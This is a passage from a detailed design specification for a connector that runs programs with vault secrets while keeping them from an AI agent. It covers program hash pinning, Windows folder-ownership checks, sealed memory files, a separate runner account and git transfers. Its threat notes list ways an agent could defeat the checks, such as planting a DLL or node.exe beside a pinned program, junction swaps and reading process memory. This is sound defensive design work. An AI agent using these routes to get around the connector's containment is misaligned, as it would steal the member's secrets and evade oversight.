    backslash (`\"` would become an escaped quote for a program that
    follows C-runtime rules); a working folder that is a drive's root;
    a variable named as one `cmd.exe` sets itself (`CD`, `DATE`,
    `TIME`, `RANDOM`, `ERRORLEVEL`, `CMDEXTVERSION`, `CMDCMDLINE`,
    `HIGHESTNUMANODENUMBER`, `__CD__`, `__APPDIR__`, any case), even a
    `--run-env` one (the secret's own variable name is not yet checked
    against this list: A3.8b); and a secret given in an environment variable whose
    bytes break any of these rules (§11 "Secret not for a batch
    file": use `file` instead). The connector's own `SystemRoot`,
    `windir`, `SystemDrive`, `PATHEXT` and
    `NoDefaultCurrentDirectoryInExePath` are exempt; its `PATH`, `TEMP`
    and `TMP` get the code-page check below.
  - **Allowed:** space and every other printable ASCII character, so a
    batch file that uses `%~1` bare (`if %~1==x`) can still be steered
    by spaces. The rule protects batch files that quote what they are
    given (`"%~1"`) or pass `%*` on, as npm's shims do.
  - **How it runs:** `"<System32>\cmd.exe" /d /e:on /v:off /s /c
    ""<bat>" "a1" …"`, with `cmd.exe` from `GetSystemDirectory` (never
    `ComSpec`), resolved, checked and held like any program; `/d` skips
    AutoRun, `/e:on` forces command extensions on (npm's shims need
    `%~dp0` and `setlocal`), `/v:off` turns off `!` expansion. A batch
    command line over 8,191 characters is `bad_request`.
  - **The file:** held (below) and hashed through the hold; it must not
    start with `MZ`, and `#!` is refused as for any program. Only on
    NTFS (renaming a folder above a held file was shown refused on NTFS
    only). `cmd.exe` reopens the file by path for each command, so
    before the process is resumed the path is reopened and must name
    the held file (final name and identity, no reparse point), or the
    process is ended. The hold lasts until the process ends.
  - **Symbolic links:** a batch file that only an administrator can
    change may run; any other (a pinned one included) runs only if the
    connector's user cannot make symbolic links (Developer Mode off and
    no `SeCreateSymbolicLinkPrivilege`), since a link set on the held
    leaf while `cmd.exe` runs could redirect the run; a failed check
    counts as "can". So with Developer Mode on, a pinned npm shim in
    `%APPDATA%\npm` is refused (`program_not_found`). (0.1.16, AG14)
    In the separate-account mode this rule no longer decides npm
    tools. A launcher in the member's profile (`%APPDATA%\npm`) cannot
    run because a runner account cannot read the member's profile and
    because, in this mode, every program, pinned or not, must sit in an
    administrator-only folder (owner a, GC #15787). The tools for runs go
    in an administrator-only folder (`npm config set prefix "C:\Program
    Files\npm-global"`, GC #15751, #15763).
  - **npm shims by name:** an absolute path without an extension that
    names a regular non-`MZ` file with `<path>.cmd` beside it is run as
    that `.cmd`, which is what is hashed and, once A3.8b sends runs,
    sent as `program` and pinned (only `.cmd` is tried).
- **The program's content** (VAULT-MESSAGING 0.85.3; owner decision of
  2026-11-05, option b). The connector reads the resolved file once,
  computes its SHA-256 as it reads, and sends it as `item.run`'s
  `sha256`. The vault pins the hash together with the path it ran from
  (`path`): it refers the run to the phone when the item has no pin for
  that program yet, or a different hash or path, and records the new
  pin when the member approves. (Owner decision of 2026-11-05, kept as
  the fallback) The connector applies the check of a program only an administrator can change (`program_not_found` otherwise: a program that the connector's user can change, or that sits in a folder that user can change, by the `--run-path` check below) to every resolved program except one equal to its entry's pinned `path`, which the catalog gives. So a pinned program moved to a changeable place is checked again. (0.1.16: not in the separate-account mode, where every program must be in an administrator-only folder, GC #15787.)
  So the first run of a bound program,
  and the first run after any change to the file (an update or a swap)
  or from another place (a copy of the file in another folder), is
  always asked on the phone, with the path and the fingerprint (and the
  old ones when they changed); a matching file then runs under the
  item's settings as before. Symbolic links are resolved first, so a
  program whose link points into a versioned folder (Homebrew's
  `Cellar`, for example) gets a new path, and one approval, at every
  update.
- **Run exactly what was hashed** (the lead's design note,
  2026-11-05). Never hash by path and then start by path: the file
  could be swapped in between, or, on Linux and macOS, written in
  place. (chosen; not in the spec. (0.1.15) A3.8a's tests showed, on
  NTFS as a standard user, that renaming the program's folder and the
  folder above it is refused while the program is held; ReFS was not
  tested.)
  - **Windows** (NTFS or ReFS volumes only, others refused, (owner decision 2026-11-05)): the
    connector opens the file with sharing that refuses writing and
    deleting (`FILE_SHARE_READ` only, not following a reparse point; an
    open that fails because another process has it open
    for writing refuses the run; the final name must equal the resolved
    path), hashes it through that handle, and
    holds the handle until the process has started. It starts the
    process suspended from the same resolved path (as
    `lpApplicationName`), checks that the started image is the held
    file, and only then resumes it: it opens the path
    `QueryFullProcessImageNameW` gives for the new process and compares
    its volume serial number and file index
    (`GetFileInformationByHandle`) with the held handle's (a path-based
    reopen, sound only because the held handle stops the file itself
    from changing);
    otherwise it ends the process and refuses the run. (0.1.19, the
    separate-account mode, the lead's call) In that mode the launcher
    (A3.10c) starts the program, and the launcher does this check: it
    reports the image's volume serial number and file index to the
    service, which compares them with the file it holds, and the
    program runs only when the service resumes it. Measured (vettid/vettid-agent#57): the service can read the started image itself
    (`QueryFullProcessImageNameW`). After the launcher has exited and
    the service has closed its handles to it, the service waits until
    the job holds only the program, checks that the program's thread is
    the program's (`GetProcessIdOfThread`), that the program is in the
    job (`IsProcessInJob`), and that its image is the pinned file; only then does it resume the program. The service's own read of the image decides; the launcher's check is a pre-check. The child's
    environment holds `NoDefaultCurrentDirectoryInExePath=1`, so the
    programs it starts are not looked up in its directory.
  - **Linux**: the connector copies the file into a sealed memory file
    (`memfd_create` with `MFD_ALLOW_SEALING` and `MFD_EXEC`, which needs
    Linux 6.3 or later: on `EINVAL` it retries without `MFD_EXEC`; then
    `F_SEAL_WRITE`, `F_SEAL_GROW`, `F_SEAL_SHRINK`, (0.1.18) on Linux 6.3
    and later `F_SEAL_EXEC`, then `F_SEAL_SEAL`)
    while hashing it, and starts that (through its `/proc/self/fd/<n>`
    path, which Go's process start can use). (0.1.15) Only an ELF file
    is run this way (so nothing runs through binfmt_misc), and one over
    512 MiB is refused (chosen; not in the spec). No one can change sealed
    content. A program that finds its own files beside itself (through
    `/proc/self/exe`) may then fail. Where the system refuses to run a
    memory file (`vm.memfd_noexec` = 2), the run is refused
    (`run_failed`) with its text; the connector never falls back to
    starting by path.
  - **Scripts** (owner decision 2026-11-05): a file that starts with `#!` is
    refused as a program (`program_not_found`), on every platform. This
    rules out npm and pip command-line tools as bound programs. A
    script's interpreter, which does the work, is not pinned, and on Linux a script cannot start
    from a sealed memory file. The agent can run the interpreter with
    the script as an argument; that run is always referred
    (VAULT-MESSAGING §10.11).
  - **macOS**, which has neither a write-refusing open nor sealed
    files: the connector copies the file into `run/<id>/bin/` while
    hashing and starts the copy. This narrows the gap but does not
    close it: an agent running as the same user can rewrite the copy
    between the hash and the start. A program that finds its own files
    beside itself may fail.

  Just before the start the connector resolves `argv[0]` again and
  refuses the run (`program_not_found`) if the path changed. The
  `program` sent and shown stays the resolved original path.
- **What the pin does not cover, said plainly** (VAULT-MESSAGING
  0.85.3). It pins the one file started, at its path. It does not pin
  what that program loads or reads: libraries beside it (on Windows a
  DLL in the program's folder is loaded first, and one in its `cwd`
  can be too), modules and plugins, or configuration in the user's own
  profile (`HOME`, `USERPROFILE` and `APPDATA` are passed, and a
  `~/.gitconfig` can make even `/usr/bin/git` run a command). Nor does
  it stop a process of the same user from opening the running program
  and reading its memory or environment (the lead's L4 of 2026-11-05:
  inherent to a same-user agent). On macOS the copy narrows the swap
  gap without closing it (above). So a program installed where only an
  administrator can change it is safer, but not safe, against an agent
  that runs as the connector's user. The README says so, and that the
  connector must not run as an administrator or root. (0.1.16) In the
  separate-account mode `HOME`, `USERPROFILE` and `APPDATA` are fresh
  folders of each run, so a profile file such as `~/.gitconfig` is not
  read.
  (0.1.15, the lead's a on GC #15388) **A batch file's pin covers the
  batch file only.** An npm shim (`.cmd`) runs `node` and the
  `node_modules\…\*.js` it names; neither is pinned, and the "only an
  administrator can change" rule covers the `.cmd`'s folder and those
  above it, not `node_modules` below it (a pinned path gets the path
  rules alone). So "this program's fingerprint was approved" means the
  launcher, not the code it runs; AA8's approval wording is to say so
  (owed with AA8). Known limits, from #42's review (analysis, not
  demonstrated): an agent can put a `node.exe` beside a pinned shim in
  `%APPDATA%\npm`, which the shim would then run with the secret,
  unreferred; a DosDevices `C:` link made by the same user could
  redirect `cmd.exe`'s per-command reopen; the fixed-path folders on
  the child's `PATH` are not checked as administrator-only; batch
  files are refused on ReFS. The separate account (below) is the full
  answer for programs in administrator-only folders, which in that mode
  is every program (owner a, GC #15787): the agent can neither change
  them nor read a run's secret.
- **A separate account is the only full protection** (0.1.10). An
  agent that runs as the same operating-system account as the
  connector can, while a run lasts, open the `file` secret, read the
  process's environment and memory, and attach to it; no check in the
  connector can stop that, since the system treats them as the same
  user. So a member who needs a secret kept from the agent itself runs
  the agent under another account than the connector and its runs.
  Today the MCP client starts the connector as its own child, in the
  agent's account. The owner has chosen (2026-11-05, option c) a mode
  that runs the connector and its runs under a separate account,
  specified in a design note (vettid.org #539; it needs a local channel
  that AG1a ruled out for the same-account connector, and now allows
  for this mode, AG14). (0.1.16) The plan: A3.10a to A3.10c and the
  installers (A5.5 for Windows, A5.6 for Linux; macOS is A5.4). A3.8b and
  A3.9 start after A5.5; A5.6 gates Linux runs only, A5.4 macOS runs.
  Until they are built, the README says so
  plainly.
- **Runs and proxies only in the separate-account mode** (0.1.16, AG14;
  AGENT-SEPARATE-ACCOUNT §2, §3, §5, §6, §8; nothing built).
  - **Only there.** `leash.run_with_secret` and `leash.open_proxy` work
    only in a service whose accounts are not the member's or an
    administrator's. Without one they answer `separate_account_required`
    (§11); a stub never falls back to running the connector in its own
    process. The same-account connector's `status` says runs and
    proxies are off (§11). macOS runs and proxies wait for A5.4 and
    signed builds (Q4 c).
  - **Under a runner account**, never the connector's: each pairing has
    two runner accounts, one per run slot (at most 2 runs at once, as
    above). A slot is used again only once every process of the
    previous run is gone (note §2; on Windows, once the run's job is
    terminated, confirmed empty and closed, with the per-run logon
    lock and its accepted residual, note 0.1.6 §2).
  - **`--run-path` and `--run-env`** are no longer the stub's flags
    (an agent could set them in its own MCP configuration). They live
    in the service's configuration file, which only an administrator
    can change; a stub given them refuses them with a NEW text (§11).
    The `--run-path` check below tests the member's
    account, the runner accounts and any non-administrator. **On Windows
    the rule is the owner as well as the ACL:** the owner of the folder
    and of each folder above it must be Administrators, SYSTEM or
    TrustedInstaller, (0.1.25, the owner's a, GC #21653) with no OWNER
    RIGHTS exception, since a member could own a folder locked by an
    OWNER RIGHTS entry and still plant a file in it; and no ACE may grant any SID other than
    Administrators, SYSTEM and TrustedInstaller (the service's own SID
    is not exempt) the rights of the 0.1.15 check (deny entries are
    skipped, since they only take rights away; an entry of a type the
    check doesn't know, or a missing access list, is refused): for the folder
    itself, any change; for each folder above it, only what replaces it
    (`DELETE`, `FILE_DELETE_CHILD` on its parent, `WRITE_DAC`,
    `WRITE_OWNER`), not adding a folder, since every user may add
    folders to `C:\`. An inherit-only ACE does not count for the
    folder it sits on. Generic rights are mapped to the file rights they
    stand for before the masks are compared. The walk runs on the fully
    resolved path (links
    and junctions resolved first, for a `--run-path` folder as for a
    program), and the program file's own owner and ACL are checked the
    same way as its folder. (0.1.25, the owner's a, GC #21653) So is
    **every file directly in the program's folder**, since a program
    loads what sits beside it, and a link, junction or other reparse
    point there is refused. Outside the system directory, a file beside
    the program that can't be read is refused.
    (The owner's a, GC #21737) Beside the program only, an owner or an
    entry with a change right may also be LOCAL SERVICE (S-1-5-19),
    NETWORK SERVICE (S-1-5-20) or a Windows service (`S-1-5-80-…`)
    other than the connector's own, since some of System32's files
    belong to them; any user or group (Users, Authenticated Users,
    Everyone, INTERACTIVE, the member, a runner), the connector's own
    service and any SID not recognized refuse. (The lead's ruling,
    Ground Control #21816, the stricter side of #21737) Only a single
    service's SID is accepted (`S-1-5-80-` and five more numbers); ALL
    SERVICES (`S-1-5-80-0`) and the service of every pairing's connector
    (`vettid-agent-*`) are refused. (The lead's ruling, Ground Control
    #21838) The installed services' names are read from the registry's
    service keys (`HKLM\SYSTEM\CurrentControlSet\Services`), not the
    service manager's listing, which leaves out a service the caller
    can't query, and each connector's SID is computed from its name; if
    the key can't be read, every service SID is refused. The names are
    read twice and must be the same set both times (order and case
    ignored), or every service SID is refused. The program, its folder
    and the folders above stay strict: Administrators, SYSTEM or
    TrustedInstaller only, for owners and change entries alike. (The
    owner's a, GC #21760) For a program in the system directory itself
    (`GetSystemDirectory`, matched by the directory's identity and final path, never a
    typed path), the other files beside it are not checked one by one:
    they are Windows', and some can't even be read by a standard user or
    the connector's service. The program, the system directory and the
    folders above are still checked strictly.
    Plain subfolders are neither checked nor walked. A folder of more than 20,000 entries is refused
    rather than checked in part (a limit chosen in A3.10c). **Every program, pinned or not** (owner a, GC
    #15787), must sit where only an administrator can change it, each
    folder up its path checked the same way: in this mode a pin fixes
    which file runs but no longer stands in for the folder check, since
    the agent could otherwise put a DLL or a `node.exe` beside a pinned
    program. A folder the member's account can change, such as
    `%APPDATA%\npm`, is refused. npm tools for runs go in an
    administrator-only folder (`npm config set prefix "C:\Program
    Files\npm-global"`, GC #15751, #15763), whose owner must then be
    set to Administrators, since Windows makes an elevated user the
    owner of a folder they create (`icacls "C:\Program Files\npm-global"
    /setowner Administrators /T`; A5.5's README gives it). `--run-env` values come
    from that file, never the service's own environment.
  - **The environment.** Each run gets fresh folders of its own for
    `HOME` or `USERPROFILE`, `APPDATA`, `LOCALAPPDATA` and the
    temporary folders, removed when it ends; the runner's profile is
    never loaded. These replace "the connector's environment when
    present" in the minimal set below, which a runner account would not
    have (note §2, §3, §6). Programs that read their known folders from
    Windows rather than the variables may fail and are noted as
    unsupported until a profile mechanism is tested.
  - **Where a run's files live.** Its `work/`, `tmp/` and `secret/`
    folders are never in a folder the member's account can read
    (note §3).
- **The directory.** `cwd` is an absolute path to an existing directory;
  absent, the run's `work/` (below). (0.1.12) The connector sends
  `program` and `cwd` as cleaned absolute paths: no trailing separator
  (except the root itself), no empty, `.` or `..` element, and no `:`
  in any element after the root, on any system (VAULT-MESSAGING 0.91.0
  §10.11; the scope is an open owner question). Each is at most 4,096
  bytes, with no control, Cf, Zl or Zp character, so a connector can
  refuse such a path itself with a plain notice. The vault refuses
  any other form. (0.1.17, VAULT-MESSAGING 0.93.0; not built) **What
  changes with `folders`.**
  - **The connector learns whether the vault is 0.93.0 or later from
    the catalog** (the lead's call; S10 rejected a capability list, so
    no capability name or `vault.status` member is added). From 0.93.0
    every catalog entry for an item with a run way carries `folders`,
    an empty list when the binding has none. **The decision comes only
    from a catalog read in the current vault session**, never from the
    state file, and the catalog is read again after a reconnect; it is
    read before a run when the connector has no entry for the item. It
    sends `inputs`, `output`, a member-folder `cwd`, or **omits `cwd`
    for `work/`**, only for an item whose entry has `folders`. For an
    item whose entry lacks it, the vault predates 0.93.0: the connector
    answers `vault_too_old` to a request that needs those members and
    **keeps sending a `work/` `cwd` as today**. Once the entry has
    `folders`, it never sends a `cwd` for `work/`; if the vault still
    answers `cwd_not_allowed {where: cwd}` for its own `work/` path, it
    reads the catalog again and **retries once without `cwd`**. The
    copy-back recheck (below) reads the current binding then.
  - **"Read only" is enforced here** (owner decision a, GC #15855). The
    service refuses a run whose `cwd` matches a binding entry with
    `write: false` while the pairing's share grants that folder write
    (`cwd_not_allowed`, the NEW text of §11 that names the folder and
    both ways out, and never a value). The member makes the share
    read-only (`vettid-agent share --name <n> <folder>` without
    `--write`) or turns the entry's `write` on. **Also (the lead's call,
    fail secure):** for an entry with `write: false`, the run is refused,
    with the same NEW text, if **the runner's token is granted any write
    or delete right on the `cwd` folder itself**, whatever granted it.
    The launcher, holding the handle as the runner, makes the check and
    reports it to the service, which decides: on Windows `AccessCheck`
    on the **program's** token (the restricted token the launcher builds,
    A3.10c, not the launcher's own) against the folder's security descriptor for
    `FILE_ADD_FILE`, `FILE_ADD_SUBDIRECTORY`, `FILE_WRITE_ATTRIBUTES`,
    `FILE_WRITE_EA` (0x10), `FILE_DELETE_CHILD`, `DELETE`, `WRITE_DAC` and
    `WRITE_OWNER`; on
    POSIX `faccessat(…, W_OK)` as the runner. **Write access deeper
    inside the folder is not checked, said plainly;** `share` without
    `--write` removes inherited write for the runners by an explicit
    deny entry (A5.5a). **Said plainly:** a run
    can reach every folder shared with that computer's pairing. An
    item's `folders` decides where a run may start (its `cwd`) and where
    files are copied, not everything a program run there can read.
    Per-item runner accounts would close that; they are not the design
    (Q3 a).
  - **The `cwd` it sends is the path as given, cleaned, never
    resolved**, so the vault compares the text the member approved. On
    POSIX the connector refuses a `\` in a `cwd`, an input path or an
    output folder with a plain notice (the vault reads `\` as a
    separator on every system, so a POSIX folder named `a\b` is
    refused, not guessed).
  - **The folder is checked on the computer, from a handle held by the runner** (the lead's call): the connector's runner opens and checks the folder:
    the run starter (A3.10c's launcher, running as the runner account) opens
    `cwd` **as the runner**, because the service never opens a member folder
    and the share grants nothing to the service's own account: on Windows a
    directory handle, opened without `FILE_SHARE_DELETE`; on POSIX
    `O_DIRECTORY|O_NOFOLLOW` at each element. It resolves the **final path
    from that handle** (`GetFinalPathNameByHandle`; on POSIX the path of the
    descriptor, not `realpath` on the name) and reports it to the service,
    which checks it against the approved entry by the operating system's own
    rules for case, short names, links and junctions (on Windows as "A run
    in a member folder, Windows" below says). **Only when the service resumes it does the process start in the held folder:** `fchdir` on the
    descriptor before `exec` on POSIX; on Windows the handle is held, still
    without `FILE_SHARE_DELETE`, until the process has started: (0.1.27)
    the launcher duplicates it into the suspended program before it
    exits (AGENT-SEPARATE-ACCOUNT 0.1.7 §3 (c)), since its own hold ends
    at its exit, before the resume (measured, vettid/vettid-agent#88).
    That stops a rename, move or delete of the folder or a folder above
    it. It does not stop an **empty** folder being turned in place into
    a junction by someone who may write its attributes or data, before the
    start or during the run (measured), and whatever reaches the folder
    by its path then follows it: the loader, the program's children and
    paths built from the working folder. So the service checks the
    folder through the held handle just before the resume, reads the
    program's working folder after it and ends the run on a mismatch,
    and reads the folder once more at the run's end (owner decisions a
    and b, GC #24013 and #24113); that detects, it does not prevent, and
    the residual, a run in the junction's target for the rest of the run
    with its secret in hand, is stated in AGENT-SEPARATE-ACCOUNT 0.1.7
    §3 (c). A match after the resume says only where the program was
    when the service looked. (Owner decision a, GC #24192.) The launcher
    also holds one entry inside `cwd` (`.git` first, then other subfolders, then folders tools rebuild, then files; 0.1.28: a link of a measured class, held as itself, only when no entry that is not a reparse point is read, and (0.1.50) only once the code for it is merged, refused until then; OneDrive unchanged: no placeholder mode is set, measured first),
    put into the program and kept by the service from that check to the
    run's end, so a folder with an entry cannot be emptied and so cannot
    become a junction for the whole run (measured, vettid/vettid-agent#89; 0.1.28: not measured for an entry in a cloud sync root the binaries see as ordinary, AGENT-SEPARATE-ACCOUNT 0.1.8 measurement (b));
    the residual is left for a folder with nothing to hold (empty or not listable; 0.1.28: a folder of only links holds one once the code for it is merged (0.1.50; it first has to show AGENT-SEPARATE-ACCOUNT §3 (c) "Still to show"), and until then, or when none can be held, refuses, GC #24510; a folder with entries none of which can be held refuses the run, GC #24215 and #24385). On POSIX
    nothing can be swapped between the check and the use (the lead's
    call). **On Windows (0.1.19, the lead's call; 0.1.26, GC #22326 a) the launcher is started by the service with `CreateProcessAsUser` on the runner's batch logon (`LogonUser`), builds a restricted token from its own token and starts the program on it with `CreateProcessAsUser`, suspended, inside the same job, in the held folder (A3.10c).** **On Windows the launcher also refuses a `cwd` with a reparse point
    anywhere in the path as given** (each element opened with
    `FILE_FLAG_OPEN_REPARSE_POINT` and checked, as `O_NOFOLLOW` does on
    POSIX; (0.1.27, chosen) a folder above `cwd` that the runner may
    not open, access denied, is passed over, not refused, since the
    runner reaches below it by traverse: a junction or symbolic link
    there still changes the final path and is refused below, but a
    mount point there is not seen, and only an administrator can make
    one; nor is a reparse tag that does not rename, such as a
    cloud-file placeholder; and this final-path compare ignores case,
    so a case-sensitive parent can hide a junction to a sibling folder
    differing only in case; (0.1.46) the service's compare with the
    entry and the shared folder keeps case, so such a sibling in
    an element of either is refused, below), **and a `cwd` whose final path from the handle differs from the
    path given beyond case and separators**; and it starts the process with
    the **final path from the handle** as its working folder, never the path
    as given (the lead's call). A folder that is not shared with the runner (A5.5a) fails to open and is refused with the working-folder text of §11, as is a path the service finds outside the approved entry (`cwd_not_allowed`); (0.1.46) on Windows each case has the text the steps below give.
  - **A run in a member folder, Windows** (0.1.46; A5.5a part 3b). In
    this order. A refusal up to and including the early report ends the
    run with nothing of the secret given to the launcher; the program
    never runs after any of them.
    1. **The form** of `cwd` (above) is checked first, before the
       connector asks a holding vault again (§4.4), so a badly formed one
       is refused without waiting.
    2. **Before the vault is asked.** The connector sends a new catalog
       request for this run, before it reserves a slot, whatever it read
       before, and takes the item's entry that holds `cwd`: the folder
       itself or one above it, element by element, with case (as the
       vault compares, VAULT-MESSAGING §10.11).
       - The item is not in the catalog: `forbidden`, as the vault answers
         for it. It has no run way: `way_not_allowed`. It has one and no
         `folders`: `vault_too_old`, as above.
       - No entry holds `cwd`: `cwd_not_allowed`, the working-folder text.
       - The catalog does not come in time: `run_failed`, the NEW text
         "Folder check failed" of §11. In time is within the tool call's
         20 s (AG9), in which this reading counts. A catalog answered with
         an error gives that error.
       - The item's `folders` breaks the vault's own rules (more than 16
         entries, a path not clean and absolute, a drive's root, two
         equal without case or nested): none of them is used, and the
         run is refused as if no entry held `cwd`.
       - The share is judged here too, by steps 4 and 5, so the member is
         not asked, and no value arrives, for a run that would be
         refused. Step 4's later reading decides.
       - This reading only saves asking for nothing; step 3 decides.
    3. **What the member approved.** The answer to `item.run` carries the
       entry the vault decided on, `folders: {cwd: {path, write}}`
       (VAULT-MESSAGING 0.100.31 §10.11): the one the approval showed,
       judged again when the approval arrived. From here on **that**
       entry decides, never the catalog's nor `folders.output`: it must
       hold `cwd`, and the run may write only if its `write` is `true`. The catalog is not read
       again: an item whose last use this run spent is no longer in it.
       An answer without `folders` is `vault_too_old` (§11, "Old vault,
       folders and files"); one whose entry is missing, can't be read (no
       boolean `write` included) or does not hold `cwd` is `run_failed`,
       "Folder check failed". Either starts nothing and wipes the value.
       **Said plainly:** a change the member makes after the vault
       answered is not seen by this run, also when the answer reached the
       computer late (asleep or offline).
    4. **The share.** Once the slot is armed (marked as starting, after
       the value arrived), and before a `file` secret is written or the
       launcher started, the service reads its record of shared folders
       and takes the finished share of this pairing that holds `cwd`,
       with case, the drive letter's aside. From the arming to the run's
       end no `share` command changes the record (as built, vettid-agent
       329d9b3). No such share is `cwd_not_allowed`, the working-folder
       text, or, when one holds `cwd` but for case, the NEW text "Folder
       name differs in capitals". A record that can't be read, or in which
       two shares hold `cwd` (`share` never writes one), is `run_failed`,
       the NEW text "Shared folders not readable".
    5. **Read only, the share.** If the entry is read only and that share
       has write, the run is refused before the launcher starts, with the
       read-only text. An entry with write and a read-only share runs;
       what it may write there is then up to the folder's access list.
    6. **The folder that was really opened.** The final path the launcher
       reports (above) must be in the entry **and** in that share, each
       element by element **with case kept**; only the drive letter's
       case is ignored. Final paths from handles give each name as the
       folder holds it, and the share's record is one too. So in a tree
       with case sensitivity on, a sibling that differs only in case in an
       element of the entry's or the share's path is refused. Below both,
       the folder opened may differ in case from `cwd` as asked: it is
       still in both.
       - Outside either in more than case: `cwd_not_allowed`, the
         working-folder text. Differing only in case: `cwd_not_allowed`,
         the NEW text "Folder name differs in capitals". An entry must be
         listed as the computer shows it, capitals included
         (VAULT-MESSAGING §10.11). A shared folder, or one above it,
         renamed in case only is not used until it is shared again.
       - The launcher can't open the folder as the runner, or refuses its
         path (a link or a short name in it, or not a folder):
         `run_failed`, the NEW text "Folder not openable".
       - **Said plainly:** a share is matched by its path, not by the
         folder's identity. Another folder put in its place is accepted
         if the runner can open it; the member's account can do that, and
         can already write into a folder it owns.
    7. **Read only, the token.** For a read-only run the launcher's
       `AccessCheck` (above) must find no right; else the read-only text.
       A check not reported as made is `run_failed`, "the launcher's
       report" (§11). The check says what the access list gave when it
       was read, just after the folder was opened; a later change of the
       list is not seen.
    - **When 6 and 7 are decided:** by the service, never by the
      launcher, at the times AGENT-SEPARATE-ACCOUNT §3 (d) gives: for an
      `env` secret and the runner-owned key file on the early report,
      before the value is written to the secret pipe, and for every run
      on the final report, before the program is resumed. For those two a
      refusal on the final report comes after the hand-over to the
      launcher. A final report whose path or read-only result differs from
      an accepted early one is `run_failed`, "the launcher's report".
    - A run in its own `work/` is checked against `work/`, case ignored;
      there a failure of 6 is `run_failed`, "the working folder" (§11),
      since no folder of the member's is involved. It is never read
      only.
- **Files in and out** (0.1.17, Q9 a; VAULT-MESSAGING 0.93.0 §10.11;
  not built; A3.10d). They need a `folders` entry, never a share: the
  stub, which runs as the member, reads the inputs and writes the
  outputs, and the service, a different account, handles the copies.
  - **Where.** Inputs are written read-only into the run's `work/in/`;
    outputs are read from the run's `work/out/`. The connector sets
    `VETTID_IN` and `VETTID_OUT` to those two absolute paths in the
    program's environment whenever the run has (0.1.21) non-empty
    `inputs` or an `output` (VAULT-MESSAGING 0.93.1: `inputs: []` is
    the same as none, so alone it sets neither; the run's `cwd` may be
    a member folder); the two names are refused
    in the request's `name` and `env`.
  - **The service checks, not the stub** (the stub is the member's
    process, which the agent can steer): the caps (at most 16 files,
    16 MiB each, 64 MiB in all, and the approved `size` of each file)
    are enforced on the bytes the service receives; an input whose real
    size is not its approved `size` stops the run before it starts. A
    link met when reading an input is hygiene only, since the agent can
    read the file anyway.
  - **Outputs** are checked by the service **after the run has ended**
    (on Windows, after the run's job is confirmed empty and closed,
    note 0.1.6 §2; on POSIX, after every process of the runner is
    gone; never while one could still write), on the opened
    handle: each element opened without following links (`openat` with
    `O_NOFOLLOW`; on Windows directory handles opened with
    `FILE_FLAG_OPEN_REPARSE_POINT`); a regular file, owned by the slot's
    runner, link count 1, not a reparse point or link; a flat name
    ((0.1.21) by VAULT-MESSAGING §10.11's flat-name rule and its list
    of reserved Windows names, `COM0`, `LPT0`, `COM¹`–`COM³`,
    `LPT¹`–`LPT³`, `CONIN$` and `CONOUT$` included, judged up to the
    first dot with trailing spaces dropped; duplicates on its key);
    only the names the request listed. Past a cap, or for any file
    that fails, the file is dropped and the answer says so. (0.1.26,
    Windows) `work/out/` itself is opened with
    `FILE_FLAG_OPEN_REPARSE_POINT`: if the run has turned it into a
    junction or another reparse point, no output is read, and the
    answer says so with texts already approved (each named output
    `copied` false with `reason` `link`, and §11's "Some files were not
    copied back"); otherwise the service keeps that handle and opens
    every output entry relative to it, so the reparse check and the
    reads hit the same folder. (0.1.31, measured by
    vettid/vettid-agent#103 in CI) A runner can turn `work\out` into a
    mount point with `FILE_WRITE_DATA` on it alone, and the copy-back
    then gives `link` for every named output.
  - **The binding is checked again at copy-back**, against the current
    binding (as a run's approval is judged again): if the output folder
    is no longer in `folders`, or no longer has `write`, nothing is
    copied back, and the answer says so. (0.1.46) Open for A3.10d: an
    item whose last use the run spent is not in the catalog any more, so
    the catalog alone can't tell that from a folder taken away.
  - **The copy-back.** The stub writes into the output folder, each file
    created new (`O_CREAT|O_EXCL`, `CREATE_NEW`), never overwriting (a
    numbered suffix if the name is taken), never through a link in the
    destination (it opens the request's folder by handle and refuses a
    link or a final path other than that string, A3.8b).
    Each output is redacted over its bytes, as standard output is
    (§4.9 "Redaction"), by the service before the bytes leave it for the
    stub; a binary file in which the value appears is changed by that, and
    the answer says which files were redacted. The limit is as for
    standard output: an encoding the redaction does not know gets
    through.
  - **The result** gains `outputs: [{name, size, copied, redacted}]`,
    one per named output (`size` of the bytes written; `copied` false,
    with its `reason`: `size`, `link`, `owner`, `binding` or `missing`).
- **Git transfers** (0.1.47, draft; owner's answer a of 2026-12-25, GC
  #34208, narrowing Q8 a; VAULT-MESSAGING 0.101.0 §10.11 "Git
  transfers"; card GC #15815; Windows, in the separate-account mode).
  (0.1.49) **Built, and off in every build**: one constant, `FileOpOn`
  (`gitTransfersOn` follows it), is false until the switch-on
  (conditions: "Measured on Windows" below, and A3.10e in "What blocks
  what"). While it is false the service doesn't list the tool, the
  channel knows no file operation, and the stub passes every line as
  before. The vault's side (AV13) is not built. A fetch or a push with the
  secret, through the tool `leash.git_transfer` (§4.1). The connector's
  git never reads the member's folder: it runs in a repository the
  service makes for the run, the commits passed in and out as one bundle
  file. Every other run of git asks the member each time
  (VAULT-MESSAGING: a run of a git entry without `git` is always
  referred).
  - **What the agent does.**
    - Push: a bundle made with its own git and no secret: `git bundle
      create <file> origin/<branch>..<branch>` for a branch the server
      has; `git bundle create <file> <branch> --not --remotes=origin`
      for a new one; the whole branch (`git bundle create <file>
      <branch>`) for an empty repository, and as the fallback when the
      first form gives an empty bundle or the push ends `bad_bundle`
      (a new branch with no new commit, or prerequisites the server's
      branch lacks); then `leash.git_transfer{item_id, field_id, op: "push",
      url, branch, id, bundle: <file>}`, `id` the commit to push
      (`git rev-parse <branch>`).
    - Fetch: `leash.git_transfer{item_id, field_id, op: "fetch", url,
      branch, have?}`, `have` the commits it already has
      (`git rev-parse origin/<branch>`); the answer names the bundle the
      stub wrote, or says `up_to_date`, and in both cases the branch's
      `tip`; then `git fetch <bundle>
      refs/heads/<branch>:refs/remotes/origin/<branch>`.
    - `url` in VAULT-MESSAGING's canonical form; the tool refuses another
      form before the vault is asked or the git server contacted
      (`bad_request`, with the rule); (0.1.49) a push's bundle may
      already be with the local service by then, which drops it. `id`
      and `have` (0–16, 40 or 64 lowercase hex digits, each `have` once)
      go to the connector, not to the vault.
  - **Before asking the vault**, the connector checks git's installation
    (below), so that no member approves a transfer that would then end
    `git_not_protected`; it checks again when the run starts, since the
    installation can change while the member decides. A `have` that is
    not a commit in `repo.git` is left out.
    (0.1.49) git is found as a run's program is ("Which git", below).
    After the check the service takes the push's bundle and reserves the
    run slot, all before the vault is asked. The transfer holds that
    slot, one of the pairing's two, until it ends, also while the member
    decides: two transfers waiting for the phone refuse every other run
    (`rate_limited_local`). A push refused before it takes its bundle (its
